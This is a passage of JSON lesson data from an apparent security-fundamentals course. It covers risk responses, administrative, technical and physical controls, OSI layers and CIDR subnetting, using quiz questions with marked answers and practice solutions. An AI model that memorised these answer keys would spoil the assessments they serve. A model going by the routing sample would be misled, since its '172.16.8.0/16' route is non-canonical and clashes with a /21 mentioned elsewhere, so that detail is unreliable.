              "q": "A teammate says, 'Nothing ever happened, so leaving port 3389 (RDP) open was fine.' What is the clearest reply?",
              "o": [
                "RDP uses encryption, so leaving port 3389 open has no real downside",
                "Likelihood is high because bots probe public RDP nonstop, and impact is full server access",
                "The internal IP 10.0.4.11 is private, so nothing was actually reachable",
                "Risk only starts after a new CVE is published for that exact RDP version"
              ],
              "a": 1,
              "why": "Risk measures likelihood and impact, not past luck. Public RDP is constantly probed and gives full host control if breached.",
              "d": {
                "0": "Encryption protects traffic in transit, not against stolen passwords, brute force, or RDP flaws.",
                "2": "The scan reached the service on the public IP 203.0.113.50, so it was externally exposed.",
                "3": "Credential stuffing and brute-force attacks work even without a brand-new CVE."
              }
            },
            {
              "q": "Why did the Nmap scan show OpenSSH 9.2p1 on port 22 as lower risk than MySQL 5.7.40 on port 3306?",
              "o": [
                "Port 22 is a lower port number, so firewalls ignore it",
                "SSH is a supported, patched remote-access service, while MySQL 5.7 is end-of-life and should not face the internet",
                "Attackers never scan port 22 on public servers",
                "MySQL does not use TCP, making it harder to secure"
              ],
              "a": 1,
              "why": "Risk depends on exposure and patch state: a current SSH server is built for remote access, whereas an end-of-life database should stay internal.",
              "d": {
                "0": "Port numbers do not determine firewall behavior or security level.",
                "2": "Port 22 is one of the most heavily scanned ports on the internet.",
                "3": "MySQL uses TCP port 3306; the issue is exposing an unpatched database to the internet."
              }
            },
            {
              "q": "Management decides to keep a legacy internal tool running because replacing it costs more than the expected loss, and signs a formal exception. Which risk response is this?",
              "o": [
                "Risk mitigation",
                "Risk transfer",
                "Risk acceptance",
                "Risk avoidance"
              ],
              "a": 2,
              "why": "Formally choosing to live with a documented risk because the fix costs more than the impact is risk acceptance.",
              "d": {
                "0": "Mitigation means adding controls or fixes to lower the risk.",
                "1": "Transfer shifts financial loss to another party, such as through insurance or a vendor contract.",
                "3": "Avoidance means stopping the risky activity or shutting down the system completely."
              }
            }
          ]
        },
        {
          "id": "controls",
          "title": "Security controls: administrative, technical, physical",
          "mins": 10,
          "puzzle": {
            "q": "An employee's work laptop is stolen from a cafe while it is still awake and unlocked. IT says, 'Don't worry, the hard drive is encrypted.' Two hours later, the thief sends emails from the employee's account. Why did drive encryption not stop them?",
            "hint": "Think about when full-disk encryption actually locks the data.",
            "answer": "Full-disk encryption protects data when a device is powered off or locked. Because the laptop was already unlocked and logged in, a short screen-lock timeout was needed as a second layer."
          },
          "analogy": {
            "model": "Think of controls like protecting a store: employee rules on closing time are administrative, the alarm system and POS login are technical, and the front door deadbolt is physical.",
            "breaks": "In real IT, controls overlap. A written rule saying 'all code needs two reviewers' is administrative, but turning on branch protection in GitHub enforces that same rule technically."
          },
          "practice": {
            "worked": "Look at C-03 in the control review: 'Badge-in-only access, door sensor, entry log'. Step 1: What actually stops someone from walking in? The physical door and badge lock, so the family is physical. Step 2: Separate the roles: the lock is preventive (blocks entry), while the sensor and log are detective (record entry).",
            "step2": "Look at C-02: 'Two-person review required before production deploy'. Right now it is only written in a wiki page. Is that administrative or technical, and what is its weak spot?",
            "step2sol": "It is purely administrative. Its weak spot is that an engineer in a hurry can still push code alone because nothing in software blocks them.",
            "step3": "An unlocked laptop with full-disk encryption is stolen. Name one preventive control and one corrective control that help close this gap.",
            "step3sol": "Preventive: a short automatic screen-lock timer (like 2 minutes). Corrective: revoking active login sessions and sending a remote-wipe command via MDM (mobile device management).",
            "blank": "Pick two controls from the Q2 review table. For each one, state its family (administrative, technical, physical), its role (preventive, detective, corrective), and one gap it does not cover."
          },
          "critique": {
            "brief": "An engineer wrote a quick guide for collecting audit evidence. One line misses what auditors actually need.",
            "code": "audit-evidence.md - evidence per control family\n- Technical ...... config export or rule dump\n- Physical ....... photo of badge reader on door\n- Administrative . link to policy PDF in wiki\n# note: if the PDF exists, the control is proven working",
            "fix": "Having a policy PDF only proves the rule was written, not that anyone follows it. Auditors need proof of operation, like signed review logs, training completion records, or change-approval tickets showing the policy was actually used."
          },
          "intro": "<p>Security controls are the safeguards you put in place to lower risk. They come in three families: <strong>Administrative</strong> (rules and policies), <strong>Technical</strong> (software and hardware settings), and <strong>Physical</strong> (locks, badges, cameras). They also have jobs: <strong>Preventive</strong> (block it), <strong>Detective</strong> (spot it), and <strong>Corrective</strong> (fix it).</p>",
          "explain": "<div class=\"explain\"><h4>Three families of controls</h4><ul><li><strong>Administrative</strong>: written policies, procedures, training, background checks, and change approvals. They set the rules for people.</li><li><strong>Technical</strong>: software and hardware safeguards like firewalls, MFA (multi-factor authentication), encryption, and file permissions.</li><li><strong>Physical</strong>: real-world barriers like badge readers, server-room locks, security cameras, and cable locks.</li></ul><h4>What a control actually does</h4><p>Every control also has a timing role:</p><ul><li><strong>Preventive</strong> stops an action before it happens (a firewall rule, MFA, or a locked door).</li><li><strong>Detective</strong> spots and records an action as or after it happens (audit logs, door sensors, or intrusion alerts).</li><li><strong>Corrective</strong> recovers or fixes damage afterward (restoring a backup, revoking a stolen token, or remote-wiping a lost laptop).</li></ul><h4>Why layering matters</h4><p>No single control covers every gap. Full-disk encryption protects a stolen laptop while it is off, but not if it is stolen unlocked. Pairing it with screen auto-lock, short session timeouts, and remote wipe gives you <strong>defense in depth</strong> (multiple layers so one failure does not become a full breach).</p><h4>Common traps</h4><ul><li>Do not confuse a written policy (administrative) with an enforced setting (technical). Policies without technical enforcement are easy to bypass.</li><li>A detective control (like a camera or log) records a problem; it does not block it.</li></ul></div>",
          "simple": {
            "title": "Who enforces it",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"40\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"135\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">POLICY</text><rect x=\"265\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"15\">SYSTEM</text><rect x=\"490\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"585\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">DOOR</text></svg>"
          },
          "artifact": {
            "caption": "control review Q2 2026: families left blank by the auditor",
            "type": "policy",
            "body": "CONTROL REVIEW · core-cache-01 · Q2 2026          reviewer: j.meyer\nref    control                                                  family\nC-01   MFA required for all VPN logins                          [ TBD ]\nC-02   Peer approval required before prod change windows        [ TBD ]\n<span class=\"hl\">C-03   Badge-in-only rack aisle, door sensor logs entries       [ TBD ]</span>\nC-04   LUKS full-disk encryption on all laptop assets           [ TBD ]\nC-05   Quarterly phishing-awareness training, HR-tracked        [ TBD ]\nC-06   Visitor escort required beyond the reception lobby       [ TBD ]",
            "notes": "<p><span class=\"an\">Key</span>C-01 and C-04 are <strong>technical</strong> (enforced by systems); C-02 and C-05 are <strong>administrative</strong> (enforced by process); C-03 and C-06 are <strong>physical</strong> (enforced at a door). The highlighted line is the boundary case: the sensor's logging is technical, but it only records: the badge and the door do the stopping.</p>"
          },
          "recall": "Families: Administrative (rules), Technical (tech), Physical (locks). Roles: Preventive (block), Detective (spot), Corrective (fix). Layer them.",
          "quiz": [
            {
              "q": "Classify C-03: badge-in-only server room access with a door sensor and entry log. Which family is it, and what does the sensor do?",
              "o": [
                "Technical: the badge reader is electronic, so it is not a physical control",
                "Physical: the badge and door physically block entry; the sensor detects and logs openings",
                "Administrative: the sensor enforces the written visitor policy",
                "Corrective: the sensor locks the door after an intruder leaves"
              ],
              "a": 1,
              "why": "Doors, locks, and badge readers control physical entry, while the sensor and log act as detective controls.",
              "d": {
                "0": "Even electronic door locks are classified as physical controls because they restrict physical space.",
                "2": "Administrative controls are written policies and procedures, not hardware sensors.",
                "3": "A door sensor detects and records openings; it does not repair damage afterward."
              }
            },
            {
              "q": "An engineer pushed code to production alone on Friday despite the two-person review policy. The team turns on a Git branch rule that blocks merges without two approvals. What kind of control is this now?",
              "o": [
                "Purely administrative: it is still just a team rule",
                "An administrative policy backed by a technical enforcement control",
                "Purely technical: the written policy no longer matters",
                "A physical control protecting the production servers"
              ],
              "a": 1,
              "why": "The two-person rule is administrative policy, and the Git branch rule is the technical control that enforces it automatically.",
              "d": {
                "0": "Once Git blocks the merge in software, there is now a technical enforcement layer too.",
                "2": "You still need the administrative policy to define who counts as an approved reviewer and when exceptions apply.",
                "3": "Git branch rules live in software and have nothing to do with physical access."
              }
            },
            {
              "q": "Full-disk encryption (C-04) protects a powered-off stolen laptop. Which companion control closes the gap if the laptop is stolen while unlocked?",
              "o": [
                "A thicker laptop carrying case",
                "Remote wipe and session revocation via device management",
                "A longer minimum password length on the login screen",
                "Labeling the laptop with an asset tag sticker"
              ],
              "a": 1,
              "why": "If a thief steals an unlocked laptop, remote wipe and revoking sessions cut off live access and erase data.",
              "d": {
                "0": "A carrying case does not protect data inside an active login session.",
                "2": "A stronger login password does not help if the laptop was already unlocked when stolen.",
                "3": "An asset tag helps track inventory, not protect active data."
              }
            },
            {
              "q": "The Q2 review marks 'RDP exposed on port 3389' as LOW risk because 'MFA is turned on for the VPN'. What is wrong with that logic?",
              "o": [
                "MFA does not work on VPNs",
                "MFA on the VPN does not protect a port that is still exposed directly to the public internet",
                "RDP on port 3389 is always low risk even without controls",
                "The reviewer forgot to attach a photo of the firewall"
              ],
              "a": 1,
              "why": "A control only lowers risk if traffic actually goes through it. Public port 3389 bypasses the VPN completely.",
              "d": {
                "0": "MFA works well on VPNs; the problem is that attackers do not have to use the VPN to reach port 3389.",
                "2": "Publicly exposed RDP is high risk because it is constantly attacked.",
                "3": "The flaw is a logic error in how the control applies, not a missing screenshot."
              }
            }
          ]
        }
      ],
      "challenge": [
        {
          "q": "The Q2 control review lists 'badge-in-only rack aisle, door sensor logs entries'. An auditor labels it 'technical' because of the sensor. What is wrong with that?",
          "o": [
            "Sensors are administrative because they follow written policy",
            "The badge and door physically block entry; the sensor only logs it, so the control family is physical",
            "Door sensors only count as physical when paired with cameras",
            "It should be tagged with all three families at once"
          ],
          "a": 1,
          "why": "Classify by what actually stops the event. The badge door blocks physical entry; the sensor just records openings.",
          "d": {
            "0": "Administrative controls are written policies and procedures, not hardware sensors.",
            "2": "A door lock or badge reader is a physical control on its own, with or without cameras.",
            "3": "Tagging every control with all three families hides which mechanism actually enforces security."
          }
        },
        {
          "q": "In ticket INC-2026-0412, the nightly backup copied the corrupt disk image offsite at 04:11. Which statement is true?",
          "o": [
            "Availability is fully solved because a copy exists offsite",
            "It copied already-corrupt data, so it cannot serve as a trustworthy restore point",
            "It is a confidentiality breach because the backup left the building",
            "Backups can never read from a failing RAID array"
          ],
          "a": 1,
          "why": "A backup taken after corruption starts simply copies the corruption. Only a verified pre-failure backup restores integrity.",
          "d": {
            "0": "Having an offsite copy does not help if the bytes inside that copy are already corrupt.",
            "2": "Sending backups to your own offsite vault is normal recovery behavior, not an unauthorized leak.",
            "3": "The log shows the backup job did read and copy the corrupt image before RAID fully took it offline."
          }
        },
        {
          "q": "sudo logs 'svc_backup : command not allowed ; COMMAND=/usr/bin/systemctl restart nginx' and a minute later logs 'USER=root ; COMMAND=/usr/bin/rsync'. What do those two lines prove?",
          "o": [
            "Authentication is broken for svc_backup because one command failed",
            "Authentication worked and authorization is per-command: systemctl was denied, rsync was allowed",
            "Someone edited /etc/sudoers between the two commands",
            "rsync ran as root by accident after systemctl failed"
          ],
          "a": 1,
          "why": "One verified user getting denied on one command and approved on another is how per-command sudoers authorization works.",
          "d": {
            "0": "'command not allowed' is an authorization rejection, not a broken password or key.",
            "2": "Nothing shows a config edit; the same sudoers file can allow rsync while denying systemctl.",
            "3": "sudo checks each command independently; a prior denial never accidentally grants the next command."
          }
        },
        {
          "q": "A scan finds end-of-life MySQL 5.7.40 on port 3306 and an exposed RDP port 3389 on a public host. Which should you close first and why?",
          "o": [
            "MySQL first because databases always outrank remote login services",
            "RDP first because public port 3389 is attacked nonstop and gives full host control if breached",
            "Neither because both services use encryption",
            "MySQL first because 5.7.40 is older than RDP"
          ],
          "a": 1,
          "why": "Prioritize by likelihood times impact: public RDP is hit constantly by automated attacks and grants full server control. Close MySQL right after.",
          "d": {
            "0": "Risk ranking depends on likelihood and impact, not a blanket rule that databases always go first.",
            "2": "Encryption protects data in transit; it does not stop brute-force logins or unpatched service bugs.",
            "3": "Software age alone does not outweigh immediate full-host remote access exposure."
          }
        },
        {
          "q": "Which one-line summary accurately captures the AAA log clues from this module?",
          "o": [
            "Authentication fails first, then authorization re-checks the password on every command",
            "Claim, prove, permit: 'authentication failure' means bad proof, 'command not allowed' means denied permission",
            "Identification and authorization happen at login; authentication happens later",
            "sudo owns all three gates, so sshd logs do not matter"
          ],
          "a": 1,
          "why": "Separating bad proof (authentication failure) from blocked policy (command not allowed) tells you which gate failed.",
          "d": {
            "0": "Authorization checks policy rules, not passwords.",
            "2": "Authentication (proving identity) always comes before authorization (checking permissions).",
            "3": "sshd handles remote login authentication, while sudo handles privilege escalation afterward."
          }
        }
      ]
    },
    {
      "id": "networking",
      "title": "Networking Essentials",
      "code": "NET",
      "skill": "Understand how packets travel across networks, IP addresses, DNS, ports, and how to read a capture.",
      "blurb": "How data moves across a network: OSI layers, IP addressing, DNS, and common ports.",
      "tags": "osi tcpip models ip addressing subnetting cidr dns records a cname mx ttl ports tcp udp protocols handshake",
      "subs": [
        {
          "id": "models",
          "title": "OSI & TCP/IP models",
          "mins": 12,
          "puzzle": {
            "q": "You try to open a company website and your browser shows an error. Other websites load fine, and your coworker confirms the company server is powered on and plugged into the network. If the cables and power are working, where else could the failure be?",
            "hint": "Think of sending a letter: the road can be open and the building standing, yet the letter still fails to reach the right person inside.",
            "answer": "Network communication works in layers (cables, addressing, delivery, and the application itself). Even when the hardware and network link are up, a blocked port or crashed web service at a higher layer can still break the page."
          },
          "analogy": {
            "model": "Think of network layers like mailing a package: your message is Layer 7 (Application), the apartment/port number is Layer 4 (Transport), the street IP address is Layer 3 (Network), and the local delivery truck using MAC addresses is Layer 2 (Data Link).",
            "breaks": "Real traffic does not always follow neat textbook boxes. Firewalls, load balancers, and VPNs inspect or re-wrap multiple layers at once, so use the model as a troubleshooting map rather than rigid law."
          },
          "practice": {
            "worked": "Look at line 2 of the tcpdump capture: '10.0.4.11.80 > 10.0.0.23.51244: Flags [S.]'. Step 1: The IP addresses (10.0.4.11 and 10.0.0.23) are Layer 3. Step 2: The ports (80 and 51244) and TCP flag [S.] (SYN-ACK) are Layer 4. Step 3: There is no HTTP payload yet, so Layer 7 has not started.",
            "step2": "A server receives [S] (SYN) packets from a client, but never sends back [S.] (SYN-ACK), and nothing appears in the web app log. Which layer is failing?",
            "step2sol": "Layer 4 (Transport). The packet reached the server's IP (Layer 3 worked), but the port is blocked by a host firewall or no service is listening on that port.",
            "step3": "In line 4 of the capture, you see 'seq 1:119' right after the handshake. What changed compared to lines 1 through 3?",
            "step3sol": "The TCP handshake is done and Layer 7 application data (118 bytes) is now moving between client and server.",
            "blank": "Walk through all 4 lines of the tcpdump artifact. For each line, name who is talking (client or server), what TCP flag is set, and what stage of the connection it represents."
          },
          "critique": {
            "brief": "Someone submitted a firewall change request to allow HTTPS traffic. Spot the dangerous mistake in the rule.",
            "code": "# firewall change request CHG-2201\nrule add: allow tcp 203.0.113.50 any -> any 443\njustification: \"port 443 is encrypted HTTPS, so it is safe\"",
            "fix": "Two flaws here. First, the rule allows 203.0.113.50 to connect out to ANY destination on port 443 (great for malware data theft), and if the direction was meant to be inbound, it is backwards. Second, port 443 encryption does not make traffic safe: attackers hide malware and stolen data inside HTTPS all the time. Fix: specify exact source and destination IPs."
          },
          "intro": "<p>Network traffic is wrapped in layers, like a letter inside an envelope inside a delivery truck. The <strong>OSI</strong> (7-layer) and <strong>TCP/IP</strong> (4-layer) models help you pinpoint where a connection broke: hardware, IP routing, ports, or the app itself. When something fails, you stop guessing and check the exact layer where packets stop.</p>",
          "explain": "<div class=\"explain\"><h4>The layers you actually troubleshoot every day</h4><p>The OSI model has 7 layers, and TCP/IP groups them into 4. In daily security work, four layers do almost all the heavy lifting:</p><ul><li><strong>Layer 2 (Data Link)</strong>: local network delivery using MAC addresses (switches and Wi-Fi).</li><li><strong>Layer 3 (Network)</strong>: routing packets across networks using IP addresses (routers).</li><li><strong>Layer 4 (Transport)</strong>: delivering traffic to the right app using ports and protocols like TCP (reliable, with a 3-way handshake: <code>SYN</code>, <code>SYN-ACK</code>, <code>ACK</code>) or UDP (fast, no handshake).</li><li><strong>Layer 7 (Application)</strong>: the actual app protocol, such as HTTP, DNS, or SSH.</li></ul><h4>Reading a packet capture</h4><p>In the <code>tcpdump</code> artifact, lines 1 to 3 show the TCP 3-way handshake: client sends <code>[S]</code> (SYN), server replies <code>[S.]</code> (SYN-ACK), client confirms <code>[.]</code> (ACK). Line 4 shows <code>seq 1:119</code>, meaning 118 bytes of real Layer 7 application data just started flowing.</p><h4>Common traps</h4><ul><li>If the app log is empty, do not assume the app is broken. Check Layer 3 and Layer 4 first: if the TCP handshake never finishes, the app never even sees a request.</li><li>A standard Layer 3/4 firewall checks IPs and ports, not what is inside encrypted Layer 7 payloads.</li></ul></div>",
          "simple": {
            "title": "Wrapped layer by layer",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"260\" y=\"8\" width=\"200\" height=\"26\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"26\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"15\">L7 DATA</text><rect x=\"260\" y=\"40\" width=\"200\" height=\"26\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"360\" y=\"58\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">L4 SEGMENT</text><rect x=\"260\" y=\"72\" width=\"200\" height=\"26\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"360\" y=\"90\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">L3 PACKET</text><rect x=\"260\" y=\"104\" width=\"200\" height=\"26\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"360\" y=\"122\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">L2 FRAME</text></svg>"
          },
          "artifact": {
            "caption": "tcpdump -nn -i eth0: one HTTP request, layer by layer",
            "type": "terminal",
            "body": "$ tcpdump -nn -i eth0 -c 4 host 10.0.0.23 and port 80\n<span class=\"cm\"># frame: MACs (L2) | packet: IPs (L3) | segment: ports, flags (L4) | payload: HTTP (L7)</span>\n12:41:07.881203 IP 10.0.0.23.51244 &gt; 10.0.4.11.80: Flags [S], seq 82111, win 64240\n12:41:07.881267 IP 10.0.4.11.80 &gt; 10.0.0.23.51244: Flags [S.], seq 991, ack 82112\n12:41:07.881540 IP 10.0.0.23.51244 &gt; 10.0.4.11.80: Flags [.], ack 992, win 64240\n<span class=\"hl\">12:41:07.882110 IP 10.0.0.23.51244 &gt; 10.0.4.11.80: Flags [P.], seq 1:119, ack 1, win 64240</span>\n<span class=\"cm\"># line 4 payload: \"GET /login HTTP/1.1\"</span>",
            "notes": "<p><span class=\"an\">Read</span>The first three lines are the TCP three-way handshake: SYN, SYN-ACK, ACK: and carry no application data. The fourth carries the payload; <strong>seq 1:119</strong> is relative byte numbering for 118 bytes of HTTP. The <code>[S.]</code> on line 2 marks SYN plus ACK from the server side.</p>"
          },
          "diagram": {
            "title": "Encapsulation: each layer wraps the next",
            "svg": "<svg viewBox=\"0 0 720 200\" role=\"img\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"20\" y=\"40\" width=\"680\" height=\"120\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"40\" y=\"62\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13.5\">L2 frame  MAC 52:54:00:11:22:33 → 52:54:00:aa:bb:cc</text><rect x=\"40\" y=\"72\" width=\"640\" height=\"80\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"60\" y=\"94\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13.5\">L3 packet  10.0.0.23 → 10.0.4.11</text><rect x=\"60\" y=\"104\" width=\"600\" height=\"40\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"80\" y=\"120\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13.5\">L4 segment  ports 51244 → 80  Flags [P.]</text><text x=\"80\" y=\"138\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">L7 payload  \"GET /login HTTP/1.1\"</text></svg>"
          },
          "recall": "L2 = MACs (local), L3 = IPs (routing), L4 = ports & TCP handshake (SYN/SYN-ACK/ACK), L7 = app data. Check lower layers before blaming the app.",
          "quiz": [
            {
              "q": "Line 2 of the capture reads '10.0.4.11.80 > 10.0.0.23.51244: Flags [S.]'. Which layers are visible in that line?",
              "o": [
                "Layer 2 (MAC addresses) and Layer 7 (HTTP headers)",
                "Layer 3 (IP addresses) and Layer 4 (ports and the TCP SYN-ACK flag)",
                "Layer 1 (cable voltage) and Layer 2 (Ethernet frame)",
                "Layer 7 only, because port 80 always means HTTP text"
              ],
              "a": 1,
              "why": "The IP addresses belong to Layer 3, while port 80, port 51244, and the [S.] (SYN-ACK) flag belong to Layer 4.",
              "d": {
                "0": "This line shows neither MAC addresses nor HTTP payload headers.",
                "2": "tcpdump without -e does not print Layer 2 MAC headers, and it cannot see Layer 1 electrical signals.",
                "3": "Port 80 is a Layer 4 TCP port number, and no Layer 7 HTTP bytes are in the handshake packet."
              }
            },
            {
              "q": "A teammate says, 'The web app is down, there is nothing in the HTTP logs.' tcpdump on the server shows incoming [S] packets, but no [S.] replies. Where should you look first?",
              "o": [
                "Layer 7: rewrite the web app code",
                "Layer 4: check the host firewall or whether the web server is actually listening on that port",
                "Layer 1: replace the Ethernet cable",
                "Layer 3: the server has no IP address"
              ],
              "a": 1,
              "why": "Incoming SYN packets prove Layer 1 to 3 work. Missing SYN-ACK replies point straight to Layer 4 (host firewall or stopped listener).",
              "d": {
                "0": "The app never received a completed connection, so the bug is below Layer 7.",
                "2": "If the cable were dead, incoming SYN packets would never arrive on the server.",
                "3": "Packets reached the server's IP address, so Layer 3 routing to the host succeeded."
              }
            },
            {
              "q": "In the artifact's last line, what does 'seq 1:119' tell you that the first three lines do not?",
              "o": [
                "The connection was reset by the server",
                "Application data is now flowing: 118 bytes of payload after the handshake",
                "The client is throttling down to 119 bytes per second",
                "The packet was dropped by a router"
              ],
              "a": 1,
              "why": "Sequence range 1:119 means 118 bytes of actual application data were sent after the 3-way handshake finished.",
              "d": {
                "0": "A reset uses the [R] flag, not a sequence payload range.",
                "2": "seq 1:119 measures the byte range in this segment, not a speed limit.",
                "3": "A capture showing the packet on the wire means it was sent, not dropped by a router."
              }
            },
            {
              "q": "A firewall rule allows TCP traffic to 203.0.113.50 on port 443. How do you classify that rule?",
              "o": [
                "An administrative control at Layer 7",
                "A technical control enforced at Layers 3 and 4 (IPs, ports, and TCP flags)",
                "A physical control at Layer 1",
                "A detective control that only logs traffic"
              ],
              "a": 1,
              "why": "A packet-filtering firewall is a technical control that matches Layer 3 IP addresses and Layer 4 ports/protocols.",
              "d": {
                "0": "Firewall rules are enforced by software/hardware (technical) and match IPs and ports (L3/L4), not written policy.",
                "2": "Firewalls filter network packets, not physical access to cables or rooms.",
                "3": "An allow/deny firewall rule actively permits or blocks traffic (preventive), not just logging."
              }
            }
          ]
        },
        {
          "id": "ip",
          "title": "IP addressing & subnetting",
          "mins": 12,
          "puzzle": {
            "q": "A school gives every classroom its own private group of network addresses so student Wi-Fi cannot reach the grading server. An admin widens the allowed address range to save time, and suddenly student laptops can reach the grading server. Why does the size of an address range matter?",
            "hint": "Compare allowing 'Room 204' versus allowing 'the entire second floor.'",
            "answer": "Network address ranges act as boundaries. Widening a range accidentally includes neighboring groups of devices and breaks network isolation."
          },
          "analogy": {
            "model": "Think of CIDR notation like a street address: in 10.0.4.77/24, '10.0.4' is the street name and '.77' is the house number. Every device on 10.0.4.0/24 is on the same street and can talk directly without a router.",
            "breaks": "Real street numbers do not double every time you remove a digit. In binary networking, shrinking the prefix by 1 (say /24 to /23) doubles the size of the network."
          },
          "practice": {
            "worked": "A host at 10.0.4.77 sends traffic to 10.0.7.20. Look at the routing table: both 'default via 10.0.4.1' (0.0.0.0/0) and '10.0.7.0/24 via 10.0.4.9' match 10.0.7.20. Step 1: Compare prefix lengths: /24 is more specific than /0. Step 2: Longest-prefix match wins, so the router sends the packet to 10.0.4.9.",
            "step2": "In the subnet 10.0.4.0/24, how many usable host IPs exist, and why can you not assign 10.0.4.255 to a server?",
            "step2sol": "There are 254 usable host IPs (10.0.4.1 through 10.0.4.254). 10.0.4.255 is reserved as the subnet broadcast address.",
            "step3": "Interface eth1 has address 172.16.8.1/16. A packet arrives for 172.16.9.5. Does the router send it to the default gateway or deliver it directly on eth1?",
            "step3sol": "It delivers it directly on eth1. Because the mask is /16, everything starting with 172.16.x.x is on the same local subnet.",
            "blank": "Explain in two or three sentences why changing a firewall allow rule from 10.0.4.11/32 to 10.0.4.0/24 or 10.0.0.0/16 increases your attack surface."
          },
          "critique": {
            "brief": "A teammate tightened a connected route on eth1 from /21 to /24. Spot what breaks.",
            "code": "# before\n172.16.8.0/21 dev eth1 proto kernel scope link\n# teammate's change\n172.16.8.0/24 dev eth1 proto kernel scope link",
            "fix": "A /21 covers 172.16.8.0 through 172.16.15.255. Shrinking it to /24 cuts off 172.16.9.x through 172.16.15.x from eth1. Traffic for those hosts now falls back to the default gateway, routing internal traffic out a path your team does not monitor."
          },
          "intro": "<p>Every device on a network has an <strong>IP address</strong> and a <strong>subnet mask</strong> (written in CIDR form like <code>/24</code>). The mask splits the address into the neighborhood (network) and the house number (host). Routers always pick the <strong>most specific matching route</strong>, so one typo in a mask can expose an entire subnet.</p>",
          "explain": "<div class=\"explain\"><h4>How CIDR masks work</h4><p>An IPv4 address has 32 bits split into four numbers (octets). The slash number tells you how many bits belong to the network prefix:</p><ul><li><code>/24</code> = 256 total addresses (<strong>254 usable</strong> for hosts; the first is the network ID and the last, like <code>.255</code>, is the broadcast address).</li><li><code>/16</code> = 65,536 addresses (the first two numbers stay fixed, like <code>172.16.x.x</code>).</li><li><code>/32</code> = 1 single host IP address (the most specific rule you can write).</li></ul><h4>Private vs. public IP ranges</h4><p>Three ranges (RFC 1918) are reserved for private internal networks and cannot route on the public internet: <code>10.0.0.0/8</code>, <code>172.16.0.0/12</code>, and <code>192.168.0.0/16</code>. Everything else (outside special ranges) is public.</p><h4>Longest-prefix match</h4><p>When a router checks its routing table, it does not just pick the first rule. It picks the <strong>longest (most specific) prefix</strong> that matches the destination IP. A <code>/24</code> rule always beats a <code>/16</code> or default <code>0.0.0.0/0</code> route.</p><h4>Common traps</h4><ul><li>Never assign the network address (<code>.0</code> in a /24) or broadcast address (<code>.255</code> in a /24) to a host.</li><li>Private IP addresses do not magically make a host safe from other internal hosts on the same network.</li></ul></div>",
          "simple": {
            "title": "Prefix splits street from house",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"360\" height=\"50\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"240\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"15\">NETWORK /24</text><rect x=\"420\" y=\"45\" width=\"240\" height=\"50\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"540\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">HOST .1-.254</text></svg>"
          },
          "artifact": {
            "caption": "ip -4 addr + ip route on a small edge router",
            "type": "terminal",
            "body": "$ ip -4 addr show eth0\n2: eth0: &lt;BROADCAST,MULTICAST,UP,LOWER_UP&gt; mtu 1500\n    inet 10.0.4.1/24 brd 10.0.4.255 scope global eth0\n$ ip -4 addr show eth1\n    inet 172.16.8.1/16 brd 172.16.255.255 scope global eth1\n$ ip route\n10.0.4.0/24 dev eth0 proto kernel scope link src 10.0.4.1\n172.16.8.0/16 dev eth1 proto kernel scope link src 172.16.8.1\n<span class=\"err\">0.0.0.0/0 via 172.16.8.254 dev eth1</span>\n<span class=\"hl\">10.0.7.0/24 via 10.0.4.9 dev eth0</span>",
            "notes": "<p><span class=\"an\">Read</span>eth0 serves 10.0.4.0/24: 254 usable host addresses (10.0.4.1 through .254; .255 is broadcast). The highlighted line is a static route: traffic for 10.0.7.x leaves via next hop 10.0.4.9, a more specific match than the 0.0.0.0/0 default, so it wins by longest-prefix rule.</p>"
          },
          "diagram": {
            "title": "Two LANs and one branch route",
